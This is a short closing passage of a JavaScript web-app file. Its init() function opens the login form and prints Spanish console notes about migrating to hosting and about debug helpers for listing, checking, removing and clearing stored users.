    return { inLocal: !!inLocal, inServer: !!inServer, local: inLocal, server: inServer };
};

// Initialize the app
function init() {
    // Mostrar formulario de login por defecto
    loginBtn.click();
    
    console.log('🚀 Aplicación iniciada');
    console.log('📝 NOTA: Cuando migres al hosting, descomenta las líneas fetch() en las funciones saveToServer(), loadFromServer() y saveVideoToServer()');
    console.log('🔧 FUNCIONES DE DEPURACIÓN disponibles en la consola:');
    console.log('   - debugGetUsers() - Ver todos los usuarios');
    console.log('   - debugCheckUser("username") - Verificar si un usuario existe');
    console.log('   - debugRemoveUser("username") - Eliminar un usuario específico');
    console.log('   - debugClearAll() - Limpiar todos los datos');
}

// Iniciar la aplicación
init();
